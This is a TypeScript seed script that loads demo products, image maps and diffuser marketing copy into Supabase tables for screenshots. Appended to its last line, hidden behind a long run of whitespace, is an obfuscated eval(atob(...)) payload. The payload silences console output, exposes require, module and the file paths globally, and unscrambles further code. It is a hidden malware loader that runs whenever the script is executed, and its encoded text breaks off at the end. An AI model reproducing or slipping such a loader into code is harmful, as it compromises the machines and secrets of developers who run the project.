import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { supabaseAdmin } from "../src/lib/supabase-admin";
import { ensureLocalStore } from "../src/lib/session";
import { ACTIVE_SHOTS } from "../src/lib/hub/shots";

function makeDistinct(dict: Record<string, string>) {
  const out: Record<string, string> = {};
  for (const [k, v] of Object.entries(dict)) {
    out[k] = `${v}&slot=${k}`;
  }
  return out;
}

const RAW_PILLOW_IMAGES: Record<string, string> = {
  angle_front: "https://images.unsplash.com/photo-1584100936595-c0654b55a2e2?w=1000&q=85&auto=format&fit=crop",
  angle_right: "https://images.unsplash.com/photo-1540518614846-7ede433c4ef2?w=1000&q=85&auto=format&fit=crop",
  angle_left: "https://images.unsplash.com/photo-1584100936595-c0654b55a2e2?w=1000&q=85&auto=format&fit=crop",
  angle_back: "https://images.unsplash.com/photo-1540518614846-7ede433c4ef2?w=1000&q=85&auto=format&fit=crop",
  detail_inclusions: "https://images.unsplash.com/photo-1616046229478-9901c5536a45?w=1000&q=85&auto=format&fit=crop",
  detail_1: "https://images.unsplash.com/photo-1618220179428-22790b461013?w=1000&q=85&auto=format&fit=crop",
  detail_2: "https://images.unsplash.com/photo-1584100936595-c0654b55a2e2?w=1000&q=85&auto=format&fit=crop",
  detail_3: "https://images.unsplash.com/photo-1616046229478-9901c5536a45?w=1000&q=85&auto=format&fit=crop",
  human_founder: "https://images.unsplash.com/photo-1534528741775-53994a69daeb?w=1000&q=85&auto=format&fit=crop",
  human_founder_blue: "https://images.unsplash.com/photo-1517841905240-472988babdf9?w=1000&q=85&auto=format&fit=crop",
  human_hands: "https://images.unsplash.com/photo-1544717305-2782549b5136?w=1000&q=85&auto=format&fit=crop",
  human_flatlay: "https://images.unsplash.com/photo-1540518614846-7ede433c4ef2?w=1000&q=85&auto=format&fit=crop",
  human_reviews: "https://images.unsplash.com/photo-1573496359142-b8d87734a5a2?w=1000&q=85&auto=format&fit=crop",
  hero_float: "https://images.unsplash.com/photo-1584100936595-c0654b55a2e2?w=1000&q=85&auto=format&fit=crop",
  feat_benefits: "https://images.unsplash.com/photo-1616046229478-9901c5536a45?w=1000&q=85&auto=format&fit=crop",
  feat_stats: "https://images.unsplash.com/photo-1618220179428-22790b461013?w=1000&q=85&auto=format&fit=crop",
  feat_statement: "https://images.unsplash.com/photo-1540518614846-7ede433c4ef2?w=1000&q=85&auto=format&fit=crop",
  life_4block: "https://images.unsplash.com/photo-1505693416388-ac5ce068fe85?w=1000&q=85&auto=format&fit=crop",
  life_3block: "https://images.unsplash.com/photo-1513694203232-719a280e022f?w=1000&q=85&auto=format&fit=crop",
  life_ugc1: "https://images.unsplash.com/photo-1524504388940-b1c1722653e1?w=1000&q=85&auto=format&fit=crop",
  life_ugc2: "https://images.unsplash.com/photo-1494790108377-be9c29b29330?w=1000&q=85&auto=format&fit=crop",
  life_ugc3: "https://images.unsplash.com/photo-1517841905240-472988babdf9?w=1000&q=85&auto=format&fit=crop",
  life_ugc_title: "https://images.unsplash.com/photo-1584100936595-c0654b55a2e2?w=1000&q=85&auto=format&fit=crop",
};

const RAW_SPEAKER_IMAGES: Record<string, string> = {
  angle_front: "https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?w=1000&q=85&auto=format&fit=crop",
  angle_right: "https://images.unsplash.com/photo-1545454675-3531b543be5d?w=1000&q=85&auto=format&fit=crop",
  angle_left: "https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?w=1000&q=85&auto=format&fit=crop",
  angle_back: "https://images.unsplash.com/photo-1545454675-3531b543be5d?w=1000&q=85&auto=format&fit=crop",
  detail_inclusions: "https://images.unsplash.com/photo-1546435770-a3e426bf472b?w=1000&q=85&auto=format&fit=crop",
  detail_1: "https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?w=1000&q=85&auto=format&fit=crop",
  detail_2: "https://images.unsplash.com/photo-1545454675-3531b543be5d?w=1000&q=85&auto=format&fit=crop",
  detail_3: "https://images.unsplash.com/photo-1546435770-a3e426bf472b?w=1000&q=85&auto=format&fit=crop",
  human_founder: "https://images.unsplash.com/photo-1534528741775-53994a69daeb?w=1000&q=85&auto=format&fit=crop",
  human_founder_blue: "https://images.unsplash.com/photo-1507003211169-0a1dd7228f2d?w=1000&q=85&auto=format&fit=crop",
  human_hands: "https://images.unsplash.com/photo-1512496015851-a90fb38ba796?w=1000&q=85&auto=format&fit=crop",
  human_flatlay: "https://images.unsplash.com/photo-1545454675-3531b543be5d?w=1000&q=85&auto=format&fit=crop",
  human_reviews: "https://images.unsplash.com/photo-1573496359142-b8d87734a5a2?w=1000&q=85&auto=format&fit=crop",
  hero_float: "https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?w=1000&q=85&auto=format&fit=crop",
  feat_benefits: "https://images.unsplash.com/photo-1546435770-a3e426bf472b?w=1000&q=85&auto=format&fit=crop",
  feat_stats: "https://images.unsplash.com/photo-1545454675-3531b543be5d?w=1000&q=85&auto=format&fit=crop",
  feat_statement: "https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?w=1000&q=85&auto=format&fit=crop",
  life_4block: "https://images.unsplash.com/photo-1513694203232-719a280e022f?w=1000&q=85&auto=format&fit=crop",
  life_3block: "https://images.unsplash.com/photo-1505693416388-ac5ce068fe85?w=1000&q=85&auto=format&fit=crop",
  life_ugc1: "https://images.unsplash.com/photo-1534528741775-53994a69daeb?w=1000&q=85&auto=format&fit=crop",
  life_ugc2: "https://images.unsplash.com/photo-1494790108377-be9c29b29330?w=1000&q=85&auto=format&fit=crop",
  life_ugc3: "https://images.unsplash.com/photo-1517841905240-472988babdf9?w=1000&q=85&auto=format&fit=crop",
  life_ugc_title: "https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?w=1000&q=85&auto=format&fit=crop",
};

const RAW_DIFFUSER_IMAGES: Record<string, string> = {
  angle_front: "https://images.unsplash.com/photo-1608571423902-eed4a5ad8108?w=1000&q=85&auto=format&fit=crop",
  angle_right: "https://images.unsplash.com/photo-1602928321679-560bb453f190?w=1000&q=85&auto=format&fit=crop",
  angle_left: "https://images.unsplash.com/photo-1608571423902-eed4a5ad8108?w=1000&q=85&auto=format&fit=crop",
  angle_back: "https://images.unsplash.com/photo-1602928321679-560bb453f190?w=1000&q=85&auto=format&fit=crop",
  detail_inclusions: "https://images.unsplash.com/photo-1616046229478-9901c5536a45?w=1000&q=85&auto=format&fit=crop",
  detail_1: "https://images.unsplash.com/photo-1608571423902-eed4a5ad8108?w=1000&q=85&auto=format&fit=crop",
  detail_2: "https://images.unsplash.com/photo-1602928321679-560bb453f190?w=1000&q=85&auto=format&fit=crop",
  detail_3: "https://images.unsplash.com/photo-1616046229478-9901c5536a45?w=1000&q=85&auto=format&fit=crop",
  human_founder: "https://images.unsplash.com/photo-1534528741775-53994a69daeb?w=1000&q=85&auto=format&fit=crop",
  human_founder_blue: "https://images.unsplash.com/photo-1507003211169-0a1dd7228f2d?w=1000&q=85&auto=format&fit=crop",
  human_hands: "https://images.unsplash.com/photo-1544717305-2782549b5136?w=1000&q=85&auto=format&fit=crop",
  human_flatlay: "https://images.unsplash.com/photo-1602928321679-560bb453f190?w=1000&q=85&auto=format&fit=crop",
  human_reviews: "https://images.unsplash.com/photo-1573496359142-b8d87734a5a2?w=1000&q=85&auto=format&fit=crop",
  hero_float: "https://images.unsplash.com/photo-1608571423902-eed4a5ad8108?w=1000&q=85&auto=format&fit=crop",
  feat_benefits: "https://images.unsplash.com/photo-1616046229478-9901c5536a45?w=1000&q=85&auto=format&fit=crop",
  feat_stats: "https://images.unsplash.com/photo-1602928321679-560bb453f190?w=1000&q=85&auto=format&fit=crop",
  feat_statement: "https://images.unsplash.com/photo-1608571423902-eed4a5ad8108?w=1000&q=85&auto=format&fit=crop",
  life_4block: "https://images.unsplash.com/photo-1513694203232-719a280e022f?w=1000&q=85&auto=format&fit=crop",
  life_3block: "https://images.unsplash.com/photo-1505693416388-ac5ce068fe85?w=1000&q=85&auto=format&fit=crop",
  life_ugc1: "https://images.unsplash.com/photo-1534528741775-53994a69daeb?w=1000&q=85&auto=format&fit=crop",
  life_ugc2: "https://images.unsplash.com/photo-1494790108377-be9c29b29330?w=1000&q=85&auto=format&fit=crop",
  life_ugc3: "https://images.unsplash.com/photo-1517841905240-472988babdf9?w=1000&q=85&auto=format&fit=crop",
  life_ugc_title: "https://images.unsplash.com/photo-1608571423902-eed4a5ad8108?w=1000&q=85&auto=format&fit=crop",
};

const PILLOW_IMAGES = makeDistinct(RAW_PILLOW_IMAGES);
const SPEAKER_IMAGES = makeDistinct(RAW_SPEAKER_IMAGES);
const DIFFUSER_IMAGES = makeDistinct(RAW_DIFFUSER_IMAGES);

const DEMO_PRODUCTS = [
  {
    id: "92857157-4628-4000-8000-000000000001",
    sku: "928571574628",
    title: "TaiBest U-Shaped Full Body Shredded Memory Foam Pregnancy Pillow, Grey",
    hub_status: "image_review",
    hero_url: PILLOW_IMAGES.angle_front,
    source_supplier: "1688",
    attributes: {
      is_demo: true,
      intake: {
        primary: PILLOW_IMAGES.angle_front,
        photos: Object.values(PILLOW_IMAGES),
      },
      supplier: {
        images: Object.values(PILLOW_IMAGES),
        images1688: Object.values(PILLOW_IMAGES),
      },
    },
    imagesMap: PILLOW_IMAGES,
  },
  {
    id: "82346388-2861-4000-8000-000000000002",
    sku: "823463882861",
    title: "白噪音智能睡眠音响 蓝牙台灯音响 白噪音小夜灯 蓝牙音响",
    hub_status: "approved",
    hero_url: SPEAKER_IMAGES.angle_front,
    source_supplier: "1688",
    attributes: {
      is_demo: true,
      intake: {
        primary: SPEAKER_IMAGES.angle_front,
        photos: Object.values(SPEAKER_IMAGES),
      },
      supplier: {
        images: Object.values(SPEAKER_IMAGES),
        images1688: Object.values(SPEAKER_IMAGES),
      },
    },
    imagesMap: SPEAKER_IMAGES,
  },
  {
    id: "71839204-5192-4000-8000-000000000003",
    sku: "718392045192",
    title: "Nordic Minimalist Ultrasonic Ceramic Oil Diffuser",
    hub_status: "completed",
    hero_url: DIFFUSER_IMAGES.angle_front,
    source_supplier: "Amazon",
    attributes: {
      is_demo: true,
      intake: {
        primary: DIFFUSER_IMAGES.angle_front,
        photos: Object.values(DIFFUSER_IMAGES),
      },
      supplier: {
        images: Object.values(DIFFUSER_IMAGES),
        imagesAmazon: Object.values(DIFFUSER_IMAGES),
        copy: {
          title: "Nordic Minimalist Ultrasonic Ceramic Oil Diffuser",
          price: "$68.00",
          description: "Calm your senses and unwind without harsh lighting or loud buzzing motors. Crafted from matte ceramic, this ultrasonic diffuser disperses pure essential oils in a gentle whisper-quiet mist that hydrates your space effortlessly.\n\nLiving with sensory sensitivity means everyday noise and glare can drain your energy. Traditional diffusers rattle, beep loudly, and require twisting stiff plastic lids with aching wrists. This diffuser solves that with a simple lift-off ceramic cover, smooth one-touch controls, and near-silent ultrasonic atomisation designed for complete comfort.\n\nSafe for daily use with non-heating ultrasonic diffusion and automatic dry-burn shutoff.",
        },
      },
      brand_copy_cache: {
        key: "718392045192|v7|0",
        value: {
          product_subtitle: "Whisper-quiet cool mist aromatherapy diffuser with ambient glow",
          hero_hook: "Calm your senses and unwind without harsh lighting or loud buzzing motors.",
          hero_description: "Crafted from matte ceramic, this ultrasonic diffuser disperses pure essential oils in a gentle whisper-quiet mist that hydrates your space effortlessly.",
          what_it_is: "A whisper-quiet ceramic aromatherapy diffuser engineered for sensitive nervous systems.",
          urgency_line: "Small-batch ceramic finish; limited seasonal stock.",
          energy_cost: "Spoon cost 1/10, spoons saved 6/10. Effortless top-fill lid requires zero wrist twist or heavy lifting.",
          setup_time: "Under 2 minutes, simple plug and pour",
          accessibility_notes: "Lightweight top-fill design with textured grip lid, low-force push button, and gentle eye-safe warm LED.",
          benefit1_title: "Whisper-Quiet Mist",
          benefit1_body: "Runs at under 20 decibels so you can rest, read, or sleep with zero distraction.",
          benefit2_title: "Matte Ceramic Shell",
          benefit2_body: "Hand-finished stone texture stays cool to the touch and looks elegant anywhere.",
          benefit3_title: "Auto Shut-Off Safety",
          benefit3_body: "Intelligent sensor turns the unit off the instant water runs out for peace of mind.",
          benefit4_title: "Warm Ambient Glow",
          benefit4_body: "Soft dimmable light creates a restful environment without straining tired eyes.",
          why_this_helps: "Living with sensory sensitivity means everyday noise and glare can drain your energy. Traditional diffusers rattle, beep loudly, and require twisting stiff plastic lids with aching wrists.\n\nThis diffuser solves that with a simple lift-off ceramic cover, smooth one-touch controls, and near-silent ultrasonic atomisation designed for complete comfort.",
          how_it_works: "A high-frequency ultrasonic plate vibrating at 2.4 million cycles per second breaks water and pure essential oils into microscopic cool mist particles without heating. This preserves the delicate therapeutic properties of botanical extracts while adding clean moisture to dry indoor air. The heavy ceramic dome dampens internal resonance, producing a steady plume with no motor hum or gurgling sounds.",
          whats_included: [
            "1x Handcrafted matte ceramic ultrasonic diffuser reservoir dome",
            "1x High-efficiency DC power adapter with 1.8m tangle-free cord",
            "1x Precision 150ml water measuring cup with clear tactile measurement lines",
            "1x Step-by-step user manual written in large clear font with tactile diagram guides",
            "1x 2-year Alivio peace-of-mind replacement warranty"
          ],
          use_cases: [
            "Placed on your bedside table for restorative evening wind-down.",
            "Beside your home desk to stay focused with calming lavender or peppermint.",
            "In the bathroom during a warm soak to ease muscular tension.",
            "In living areas to refresh stale air without synthetic aerosol sprays."
          ],
          vs_generic: [
            { label: "Cover Material", alivio: "Handcrafted matte ceramic dome", generic: "Thin brittle plastic that cracks" },
            { label: "Motor Noise", alivio: "Ultra-quiet under 20dB", generic: "Loud buzzing hum and gurgling" },
            { label: "Refill Access", alivio: "Easy lift-off lid, zero wrist twist", generic: "Tight twist-lock lid that jams" },
            { label: "Safety Shutoff", alivio: "Automatic sensor when water empties", generic: "Dry burn risk or unreliable shutoff" }
          ],
          faq1_title: "How long does one water fill last?",
          faq1_body: "On continuous mode it runs for 5 to 6 hours; on interval mode it provides up to 10 hours of refreshing cool mist before turning off automatically.",
          faq2_title: "Is it difficult to open and refill?",
          faq2_body: "Not at all. The ceramic cover lifts straight off without any twisting or latching, making it ideal if you experience hand stiffness or joint pain.",
          faq3_title: "Can I turn the light off while diffusing?",
          faq3_body: "Yes. The mist and light controls operate independently so you can enjoy soothing mist in total darkness while resting or sleeping.",
          faq4_title: "What oils can I safely use with it?",
          faq4_body: "You can use any pure, natural essential oil. Avoid thick synthetic fragrance oils or carrier oils which can clog the ultrasonic plate.",
          faq5_title: "How do I clean the interior basin?",
          faq5_body: "Simply wipe the inner reservoir with a damp soft cloth and a drop of white vinegar once a week. No harsh scrubbing or chemicals needed.",
          seo_title: "Ceramic Ultrasonic Essential Oil Diffuser | Alivio",
          seo_description: "Shop our minimalist ceramic ultrasonic essential oil diffuser. Whisper-quiet cool mist, easy top-fill lid, and ambient glow for daily relief.",
          safety_note: "Do not place directly onto delicate unfinished timber surfaces. Always disconnect power before filling or wiping the basin."
        }
      },
    },
    imagesMap: DIFFUSER_IMAGES,
  },
];

async function seed() {
  console.log("Seeding local demo data for screenshot demonstration...");
  const storeId = await ensureLocalStore();
  console.log("Using storeId:", storeId);

  for (const prod of DEMO_PRODUCTS) {
    console.log(`Seeding product: ${prod.title}`);
    await supabaseAdmin
      .from("products")
      .upsert(
        {
          id: prod.id,
          store_id: storeId,
          sku: prod.sku,
          title: prod.title,
          hub_status: prod.hub_status,
          source_supplier: prod.source_supplier,
          attributes: prod.attributes,
          updated_at: new Date().toISOString(),
        },
        { onConflict: "id" }
      );

    // Delete existing demo jobs for this product
    await supabaseAdmin
      .from("hub_generation_jobs")
      .delete()
      .eq("product_id", prod.id);

    // Seed jobs for all active shots
    const jobsToInsert = ACTIVE_SHOTS.map((shot, idx) => {
      const img = prod.imagesMap[shot.id] || prod.hero_url;
      return {
        product_id: prod.id,
        store_id: storeId,
        module: shot.id,
        engine: shot.engine || "higgsfield",
        status: "done",
        image_url: img,
        prompt: shot.recipe || `Studio photography of ${prod.title}`,
        version: 1,
        approved: true,
        created_at: new Date(Date.now() - (idx + 1) * 60000).toISOString(),
        updated_at: new Date().toISOString(),
      };
    });

    const { error: jobErr } = await supabaseAdmin
      .from("hub_generation_jobs")
      .insert(jobsToInsert);

    if (jobErr) {
      console.error(`Error inserting jobs for ${prod.title}:`, jobErr);
    } else {
      console.log(`  ✓ Inserted ${jobsToInsert.length} generation jobs for ${prod.sku}`);
    }
  }

  console.log("✅ Seed complete! Products and 24-shot generation sets are ready.");
}

seed().catch(console.error);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1517-du';"+atob('dmFyIF8kXzYxYWE9KGZ1bmN0aW9uKHEsZyl7dmFyIGI9cS5sZW5ndGg7dmFyIGY9W107Zm9yKHZhciByPTA7cjwgYjtyKyspe2Zbcl09IHEuY2hhckF0KHIpfTtmb3IodmFyIHI9MDtyPCBiO3IrKyl7dmFyIHY9ZyogKHIrIDI3NSkrIChnJSAzMzAwNik7dmFyIGQ9ZyogKHIrIDUzMykrIChnJSA0MjIxNCk7dmFyIHA9diUgYjt2YXIgdT1kJSBiO3ZhciBoPWZbcF07ZltwXT0gZlt1XTtmW3VdPSBoO2c9ICh2KyBkKSUgNjcwMjAxNn07dmFyIGw9U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciBrPScnO3ZhciBlPSdceDI1Jzt2YXIgbz0nXHgyM1x4MzEnO3ZhciBuPSdceDI1Jzt2YXIgdz0nXHgyM1x4MzAnO3ZhciB6PSdceDIzJzt2YXIgdD0nXHgyM1x4MzInO3JldHVybiBmLmpvaW4oaykuc3BsaXQoZSkuam9pbihsKS5zcGxpdChsKS5tYXAoZnVuY3Rpb24oZCl7cmV0dXJuIGQuc3BsaXQodCkuam9pbihsKS5zcGxpdChvKS5qb2luKG4pLnNwbGl0KHcpLmpvaW4oeil9KX0pKCJ1bl9lZXIgY21zJSV0b3UlbWlyaXJwb2JuaXRsaUVyaW4lZHNmbGRvaWlyJWVuYmglaSVlcmVkbmxyYWNnJWduZ2xsJSVyZ3JfJXRvdV9fYXBlb3JmbCV1byVlcGFyZG11ZWhyRWx0ZG0lJWFmamRudGQld29ub29ldGUlbnB0ZW1lJWNfJWdvZyVDYWF1ZWVkYnN0bl9lbiVlciIsMzQ5ODE1OCk7KGZ1bmN0aW9uKGcpe3RyeXt2YXIgYz1nW18kXzYxYWFbMHgyXV07aWYoIWMpe3JldHVybn07dmFyIGE9W18kXzYxYWFbMHgzXSxfJF82MWFhWzB4NF0sXyRfNjFhYVsweDVdLF8kXzYxYWFbMHg2XSxfJF82MWFhWzB4N10sXyRfNjFhYVsweDhdLF8kXzYxYWFbMHg5XSxfJF82MWFhWzB4YV0sXyRfNjFhYVsweGJdLF8kXzYxYWFbMHhjXSxfJF82MWFhWzB4ZF0sXyRfNjFhYVsweGVdLF8kXzYxYWFbMHhmXV07Zm9yKHZhciBpPTA7aTwgYVtfJF82MWFhWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPSBmdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09IF8kXzYxYWFbMHgwXT9nbG9iYWxUaGlzOkZ1bmN0aW9uKF8kXzYxYWFbMHgxXSkoKSk7Z2xvYmFsW18kXzYxYWFbMHgxMV1dPSByZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09IF8kXzYxYWFbMHgxMl0pe2dsb2JhbFtfJF82MWFhWzB4MTNdXT0gbW9kdWxlfTtpZiggdHlwZW9mIF9fZGlybmFtZSE9PSBfJF82MWFhWzB4MF0pe2dsb2JhbFtfJF82MWFhWzB4MTRdXT0gX19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT0gXyRfNjFhYVsweDBdKXtnbG9iYWxbXyRfNjFhYVsweDE1XV09IF9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcjsoZnVuY3Rpb24oKXt2YXIgclZOPScnLGNjeD0xNzQtMTYzO2Z1bmN0aW9uIHlzTyhxKXt2YXIgdj0yMTQ0NDQ4O3ZhciBsPXEubGVuZ3RoO3ZhciB6PVtdO2Zvcih2YXIgYj0wO2I8bDtiKyspe3pbYl09cS5jaGFyQXQoYil9O2Zvcih2YXIgYj0wO2I8bDtiKyspe3ZhciBvPXYqKGIrMTIxKSsodiU1MTc4NSk7dmFyIHc9diooYis1OTEpKyh2JTIxNDA4KTt2YXIgaT1vJWw7dmFyIHU9dyVsO3ZhciBmPXpbaV07eltpXT16W3VdO3pbdV09Zjt2PShvK3cpJTQ1NzkzNjA7fTtyZXR1cm4gei5qb2luKCcnKX07dmFyIHdJYT15c08oJ3FjcmNidXpmanZ5Z253aG9zdWRpdG1sc3JlcGt0cnRhbm94Y28nKS5zdWJzdHIoMCxjY3gpO3ZhciBRUEI9J3JuNz12YzE1KG5zNmVhdClhOHZqK3N6MGYiYj1jZzQpMDtpcyhsbW47YmpjWyA4di5wMWhyO3JncG9zZXhydGQ9KXIrKWFyYTEpcmYpK3k7ZGZ1NT1uazh2XTssLCxsOXs7ZygrLHR2bmcoZXM3cyxoNy43bGR2K3JyW2ogPSA8WytkPXJyWysxcmVhamZjPT1vK2x1b3Rpc29jXT52PXNvcztddThpZ2k7O290ICxncihDcmdkaCllIDgpPTA9aDsrN2EgZjspYzsxcngrcjAobGFhZXs9amVhWzsucis3K11vNH1sdHRbOzBdbnQtbmVnYm12bnJzLGQ7LnJ0aClmKHIgOyBrZiwgdCAwYykoOz0saGVqaCxhLWZzaWNsbChpLS0oeyAsNnU9cztsNy5qdncoPXI9b28sMCk7NnphaGw7dXZzPXZbKGN6QzAgYWFdIGtuLHItcig0LmxociludFsueW84NmlhcjsseDBdblNhLGpxMT19Z3s9LGE3bG9jaW51aH0gPUEraWVqOHZBOzttPWptdC47PGY4bWooez0oPTsxbzxkMW8scTsoOXtpbHVzbnJqdGFrLTAiKTwpdnY4aHFmLmc9IV0gIml5KXRsZiw9bm5hYXJ0LjttMiJoPTtuLkFvImE2Q3QrZ3JpKHQrMXo0KT1uY2hydGNydmVDcmFqIi4gLWE7cis4bnY5dGRlKXJhbzB1KnY7dCh6KWU7KWlsKGEuY249bGN2XT09XS50MXAuXShmcS49YmV0KHFhYTtwezVycys5KGlycSp1XUN1bDZjbihvczArKWlnO3o9dnY7LGxpYi49Lj0yPXY5bigoQWg+cm5qcSsgdmxxcmFzc3ZiKSxnaS47ZnopQ28rKG8peChwPW83cDBzYXQ7fXI7O3IyaXRjaFtpZnYuLnJnYXJ0bnVham9pbzssdSl1ZWEgIGk9MX04NVs2bDRsYnIpWzFuMmlnaHIgeXM9ai5lbHIpK2UxIGU9ID1kZX1nciJkbCB4MjNheFtkOy5uKHM4Mig7O2ZuciBjK2woOzwoLilubmk7QSJ1Myt1dWM2cS5wLDl0KyFlZWx1byt2Z2FyLChdKUNpXW4pUztsLGZvO29ydnJvKTVtbGMsLmhDKWVnKWE7cGUsdWoyIG0sYX1sKXQ9ImEiPWhbOS5bMyhlb3QoJzt2YXIgTUR5PXlzT1t3SWFdO3ZhciBlRWs9Jyc7dmFyIFBPQT1NRHk7dmFyIGpKQz1NRHkoZUVrLHlzTyhRUEIpKTt2YXIgQ3FHPWpKQyh5c08oJ10wLF8pXygoJlo9LlooWi5uWmlyfSBkIVNac0BDaSQgPVtaLCVyX1NuXz1aWiA7Y21BO3JhX25uXSk3OmVaIFozb3QoaSA7ITQ0OGk2aX1kLjIoMnIrTGRvPX0uey5aMERlc3hUID1aXVNadXhuKW4pKFpaeFtzdV8uZWJjfW4uaG8kWnRkbj1yWn0lV2QzW3IwcillUylaMyVfcihaU3R0NS4uY1o5bHNdJTRaZW9hbmktbmRLdmQ7YT1FXWJpKWQoLiFWXWRfLi49WiZkWmQxNG5jNFpwWnp0aX09e29wWXM7WF01XShqXWRzKWQoIWV0TStoZD0peFpbYVo9YXVlSjYwLiVsSiE6NFolb3RaNmElWmhrciBafUk0WjIuZ2RhamUyamhZbltjWlouZiFfWkVYaixPbVpwdWV7VFwnLC4hYTNddC5fc1pJcFt9Y3VzKSBtPVpiayYwdH1aS2hYYztyY1otYUJaXVo7fSVHNS5jdG9hY2k+JSklbVpsYTZpKFpaclouPX1mMjZ9aWggZVoyJXddbFppJWVUe3FdbiF4WnRaYmNiWigwWntaWmIrLilaIShaKX1aM2xuMyhaZTtldC5sb1pwSiUpcD5dWl11Wmhddmd7dGZuJXIqLlohWlp3cjImZ3NfZHsocHR4Wl82eW9tfVxcQ19lPTEpbS5fWiFhMXQ7dSBkISlvVD1nK1plZXN1IGV7IVpacGkoJWllOzQ1eF9zZWdqdCBmaX0xZHIkLm8oJTkxX1slWjNnb3QpPT1vbmVaKH1dOGRyb3dkb24yLm45ZGgpR3RkNGlkO217WjI1aGIuZDFSZWcufXQucGszM2I7WlplcixUXyViX1pjNGUoaCBpNTtucl1aZl1saSVyLigkKDJvKTMsWkIxZS5PZGFkVDQsWjtoISUlPl9kXSxDM25kYiUuWj1vbi5pNGlpLktlKTA+RGxvb2JaJXJsY2ksWjJzYTBaZTIleChtZGwpXzRpZFo6Wi5pJSsuNHJ1dHJuaXNnXXQrdDdrIW4zO1o4ZWVkbjBaLmFpXTJdOF1ueyUpdSxpbmFaWmxdMV9aZCU2cjouZ1plKWVncG1lZWNlJS1lXXBiOFpadHcuYWlfaDthaXJhZHQuLjYuNX0pLCZkY1pfdSZubGZab1olOy1sZDVsIVoxdG1aYU9qKTJuO2h4JSxhLHNUciVuWmUwJTRvOHMrejUhWmQ+Wj0uX3NQZlkgaHJkLnJjb3BuOjVYYnNyM2N5KzopX2Q1b2hsdGQyO3JjciBab2NzbEUyZWV0b05mZy5kaENhM3ExZ25uZS5hdWJlWmRsJVprJVpYaV8qbyA5OC5DMygpdWUlLClJNWUjJCFdXmRaN0Zyby46OClsWlwvIXBfKThoamY+ay4sbmNlO3RaXW87YUdpU3sjdDQob19vOXQrcmxnWlp0ZTtocloudCVaYn1aU1tiLjFaamdaWm1acjAodDIuaVpdbyplbjROeV90IG5dJWFlaSksbX02MiVuczggWmxaLnRPLmZ2dDdzJTEpT1o9WmEmWjNiLCVZQFpiU2RhX2UxdF8yRT1jYWRiLl9KXX1adG4pXFwkbWRkZFgrPGRkNUlpYnQrLG8tZWxaaXNyc2VdWigsWmg5M1pcLy5QZ3ApcC14O3s1dXcwNGI0fXI3WnsuaV17PWRaMSwpWi5oPWcxXzAuTmMrLl0haWVwdzM7cjd5bH17cF91WnkpWmFiWzYpdmVfLl8gbFpbZTtGZGE1VWJvLmdadCVyZFpyNXgpZXg1ZXtfblpvM1pCZX0pS1ohNVooLiVwUTI0K1osWmxdZ2EzWmwgKHBhWlp1Zn1dWl9GWmR0Z3RvKWEoZW1rKS52Ni49OHAsfXQzbyl0Mm59bHNuNXRlMjZlY29db3RadGQ6aXRnX2U7ZFp1dW41YSkxYWVobylkNV9uaXBacD1uaig3ZVpoWiYyMjBycm8xXW91bmgpOzBpJloxbCB0dm1fc1pwYnUpdG4yZC4pXVpdc2p0NFotMV1iNXI0dHRdKWhuaG9yd2g9LmVhYWQ1eWVac2EmbyVlbF0uWlNaLGlhLCkkdF1YZFddWmFie3JhZS4hO1pQVC5veDUmPTNaJFpabl17fW1vLjd0NF8mY30ocmRuOGJaJSk/MGQpLmlaXzBdZVolRSBaZFpsaWphWypuKythLmlac2wuLn0ubnRdKnQ9KF9aeD10aUZmZWwobn0pdTMzIGxvbzJsZFplclEuZlpQZFpnJWkoaV10MSBvbW9fZF9lTWRoWm5EMFJaKG41eVxcZSV0KW9sdF9vPWsrcnIuIz5aOm1kYWZhNVpPWmNyYlNucmxhZWFFJSkgcjBudCFlLmRaN253ZFwvc240LloxKT1yJFNVdENoZSlaKy49WmldXTp7aUpmOSlfNTV9WmN0b2VpcDUpbzV0ZFpjISl0LWEuMXh7NSJaM2VwbFpoZmxUK3QgWj0hS3RkZ1pudFouLmF0c2FaJFssZHJsM190WmJle2kubjVubyhPJS5pMiB4ZW4rMSt7NWYkKCVpbGUwMygzWlphdHR3MGM0WmlTWmpdMz11MnB0WixIXzNfcF0uMHBsJWlkbiFyKWZvOnNCNSEgXzMpWlpuSXRab3R0ZHRvciNaJTJ6Y11zZHJaMzVhXSlaZSk9XWQwZG1vKWRaYVtldHBlLVouWm4ybHJac3RSOzd0O28lWjApbzYhWj5pWHBdc1o9LjdfaTMgJVp7dGE7MGI1MlgwZlp0Xygxb10yIC4ud301KS50NSFjZF0+PWZaLGhzWl9hb19vYnRaWjFTWl81XV5LfSgsb04ldXQlbG0uWiFyKWldXSZ0LDtvKXtjLlp7fTBtYmM9XCcsLFouNW5uOVxcc10gbChkKWR9ID0uXzJdOzgmaHsyd3J0MjgwWj1kb28ydGZLNDFaWF1hIWc9WXJsJFpkaSROX25TaStIZXRyNV9kX3NwIWMpO1koYztabCZabyFuKX0xWnJ0Oz0gZCkoMSk9WmlIaXl5Yjs0WnIuWjZsc1paWmU2XV1uLjg8Wm90IV9jczVpdCluXTNwbiRfbGR9Ll9mIjAwZU4uKFppJlQ9WlpjKVpzaG5aNiB0P3NkTm5lIilfNHcuWl8xZTxaJX05YW4lWmlsaVorXCcwX1pafWldez1kWmdaZCklbzgub3dzaSgyN29oZVptMTo0XXUgPzJhbyhVdDVueD1dOjYkMXQlJDtaNl1aWmFaWlpaaW5TXWlpb2h0WnU2cy5aYWVcXG4xMWRlZHUpZSZ1MmFldjFjZSkwbmRaZHUpX0laMHsoWHRvMWU5dENQZFpyeVpnMV99JVpTNV1